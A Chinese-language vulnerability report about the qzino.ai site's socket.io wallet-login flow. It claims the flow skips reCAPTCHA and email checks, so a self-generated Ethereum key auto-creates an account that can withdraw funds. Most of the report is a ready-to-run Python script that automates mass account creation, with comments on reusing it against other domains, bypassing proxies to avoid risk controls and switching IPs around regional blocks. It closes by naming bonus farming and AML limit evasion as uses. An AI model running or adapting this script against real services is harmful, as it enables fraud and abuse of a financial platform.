# qzino.ai 钱包登录链（socket.io / Engine.IO v4）未校验 reCAPTCHA 与邮箱 → 任意私钥自动建号

## 结论
同一站点的两条注册通道防护强度不一致：
- `POST /api/signup`：强制 Google reCAPTCHA v3（sitekey `6LcOeRosAAAAAM36lxZNFle4K7xDHfAG_upLOZeL`），`recaptchaToken` 传 `dummy` / 空 / `null` / 伪随机一律 `HTTP 400 {"statusCode":"1422","error":"Invalid value"}`。
- `socket.io` 钱包登录链 `auth.nonce → auth.sign`：不校验 reCAPTCHA、不需要邮箱/OTP/邀请码，服务端对**任意钱包地址**下发 nonce，客户端用自生成 ETH 私钥对 nonce 做 EIP-191 `personal_sign` 即通过，首次签名即**自动创建账号**并下发有效 JWT，`user.canWithdraw=true`。

## 前置条件
1. `pip install requests eth-account`（实测 eth_account 0.14）；
2. 无需任何既有账号/邮箱/接码；
3. 请求需带浏览器 UA + `Origin: https://qzino.ai` + `Referer: https://qzino.ai/en/`；
4. 出口 IP 不能落在站点 `is_restrict` 区域（实测 HK 出口 `profile.getMyNetworkLocation` 返回 `is_restrict=false`）；经平台代理时注意 `trust_env=False` / `--noproxy '*'`。

## 协议要点（Engine.IO v4 polling）
| 步骤 | 请求 | 期望响应 |
|---|---|---|
| 握手 | `GET /socket.io/?EIO=4&transport=polling` | `0{"sid":"<sid>","upgrades":["websocket"],"pingInterval":25000,"pingTimeout":10000}` |
| 建命名空间 | `POST /socket.io/?EIO=4&transport=polling&sid=<sid>`，body `40` | `40{"sid":"<sid>"}` |
| 发事件 | `POST ...&sid=<sid>`，body `42<ackId>["<event>",<payload>]` | 轮询 `GET ...&sid=<sid>` 取 `43<ackId>[<data>]` |
| 取 nonce | event `auth.nonce`，payload `{"country":"HK","isAcceptedTerms":true,"address":"0x<自生成地址>","fingerprint":"<随机 hex>","lang":"en","wallet_name":"MetaMask","client_id":"<uuid>"}` | `431[{"nonce":"2bc0225f3ce55"}]` |
| 签名登录 | event `auth.sign`，payload `{"address":"0x...","signature":"0x<EIP-191 签名>","fingerprint":"..."}` | `432[{"token":"eyJhbGciOiJIUzI1NiIs..."}]` |
| 拉会话 | event `profile.token`，payload `{"token":"<JWT>","currency":"USDT","fingerprint":"...","tz":-480}` | `433[{"response":{"user":{...}}}]` |

## 可直接复现脚本
```python
#!/usr/bin/env python3
# pip install requests eth-account
# 用法：python qzino_socketio_wallet_signup.py
import json, uuid, requests
from eth_account import Account
from eth_account.messages import encode_defunct

BASE = "https://qzino.ai"          # 换目标主域即可复用
UA   = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")
HEAD = {"User-Agent": UA, "Origin": BASE, "Referer": BASE + "/en/"}
URL  = BASE + "/socket.io/?EIO=4&transport=polling"

s = requests.Session()
s.trust_env = False                # 不走系统代理，避免出口被风控
s.headers.update(HEAD)


def get_poll(sid=None, timeout=20):
    u = URL + (f"&sid={sid}" if sid else "")
    return s.get(u, timeout=timeout)


def post_poll(sid, body, timeout=20):
    return s.post(f"{URL}&sid={sid}", data=body,
                  headers={"Content-Type": "text/plain;charset=UTF-8"},
                  timeout=timeout)


def handshake():
    r = get_poll()
    assert r.status_code == 200 and r.text.startswith("0"), r.text[:120]
    sid = json.loads(r.text[1:])["sid"]
    post_poll(sid, "40")            # 打开默认命名空间
    get_poll(sid)                   # drain
    return sid


def emit(sid, event, payload, ack_id):
    """发一条 42<ackId>[event,payload]，轮询取回 43<ackId>[data]"""
    post_poll(sid, "42" + str(ack_id) +
              json.dumps([event, payload], separators=(",", ":")))
    want = "43" + str(ack_id)
    for _ in range(6):
        r = get_poll(sid)
        for part in r.text.split("\x1e"):     # EIO4 polling 多包分隔符
            if part.startswith(want):
                return json.loads(part[len(want):])
    raise RuntimeError(f"no ack for {event}")


def main():
    sid = handshake()
    print("[+] sid =", sid)

    acct = Account.create()                 # 完全自生成的以太坊私钥
    fp = uuid.uuid4().hex
    base = {
        "address": acct.address,
        "fingerprint": fp,
    }

    # 1) 取 nonce —— payload 中不含任何 reCAPTCHA / 邮箱字段
    nonce_payload = dict(base, country="HK", isAcceptedTerms=True,
                         lang="en", wallet_name="MetaMask",
                         client_id=str(uuid.uuid4()))
    nonce = emit(sid, "auth.nonce", nonce_payload, 1)[0]["nonce"]
    print("[+] nonce =", nonce)

    # 2) EIP-191 personal_sign；签名与 auth.nonce 的 address 必须一致
    signed = Account.sign_message(encode_defunct(text=nonce),
                                  private_key=acct.key)
    sig = "0x" + signed.signature.hex()

    # 3) 首次签名即自动建号，返回 JWT
    token = emit(sid, "auth.sign",
                 {"address": acct.address, "signature": sig,
                  "fingerprint": fp}, 2)[0]["token"]
    print("[+] JWT =", token)

    # 4) 用 JWT 拉会话，校验 canWithdraw / email / 2FA
    prof = emit(sid, "profile.token",
                {"token": token, "currency": "USDT",
                 "fingerprint": fp, "tz": -480}, 3)
    print(json.dumps(prof, ensure_ascii=False, indent=2))
    user = prof[0]["response"]["user"]
    assert user.get("canWithdraw") is True
    return token, user


if __name__ == "__main__":
    main()
```

## 实测响应样本（脱敏）
```
GET  /socket.io/?EIO=4&transport=polling
 -> 0{"sid":"9_tP_vFkdyJhUxGaABGW","upgrades":["websocket"],"pingInterval":25000,"pingTimeout":10000}
POST body=40
 -> 40{"sid":"9_tP_vFkdyJhUxGaABGW"}
auth.nonce ack
 -> 431[{"nonce":"2bc0225f3ce55"}]
auth.sign ack
 -> 432[{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VySWQiOiI2YWYzNTgyNWZjYzIwM2Y5N2M0ZDNkOGMiLCJqdGkiOiJhM2NmNTgzNi0wMTg2LTQ5ZDgtYTdhMy05N2I0N2Q3ZWY4YWYiLCJpYXQiOjE3OTQzMzI3MjAsImV4cCI6MTc5NTMzOTEyMH0.<REDACTED>"}]
profile.token ack
 -> 433[{"response":{"user":{"_id":"6af35825fcc203f97c4d3d8c","name":"Qzer_2835056",
       "email":"","twoFactorEnabled":false,"canWithdraw":true,
       "currencies":{"usd":{"balance":0}},"regDate":"2026-11-10T17:45:09.180Z"}}}]
```

## 反向对照
```
POST https://qzino.ai/api/signup
Content-Type: application/json
{"email":"...","password":"...","recaptchaToken":"dummy"}
 -> HTTP 400 {"statusCode":"1422","error":"Invalid value"}
# recaptchaToken 传 空 / null / 伪随机 同样 400，说明 HTTP 通道的确在验 reCAPTCHA v3
```

## 判据与失败排查
- **成立判据**：`431[{nonce}]` 且 `432[{token}]` 且 `profile.token` 返回 `canWithdraw=true` 的 user 对象，全过程无验证码/邮箱交互；JWT 可直接用于站点其余钱包/资金接口。
- **握手拿不到 sid**：EIO 版本要 4、必须 `transport=polling`、URL 用 `/socket.io/`（尾斜杠）。
- **POST 40 无回显**：`sid` 必须与握手的 sid 一致；注意 Content-Type 为 text/plain。
- **签名被拒**：nonce 要原样做 `encode_defunct(text=nonce)`（自动加 `\x19Ethereum Signed Message:\n<len>` 前缀）；签名 hex 要带 `0x`；`address` 必须等于签名私钥的地址，且与 `auth.nonce` 请求中的完全一致。
- **403 / 地区拒绝**：出口 IP 落在 `is_restrict` 区域，换出口后重试。
- **拿不到 ack**：emit 后必须 GET 同 sid 的 polling URL；多包用 `\x1e` 拆分后按 `43<ackId>` 匹配。

## 影响
无需邮箱、验证码、邀请即可**无限批量建号**；新号默认 `canWithdraw=true`，可直接进入出款/赠金链路，可被用于批量领赠金/返水、规避 AML 单账号限额、或作为出款链路的会话入口。严重度按注册防滥用面记 medium。
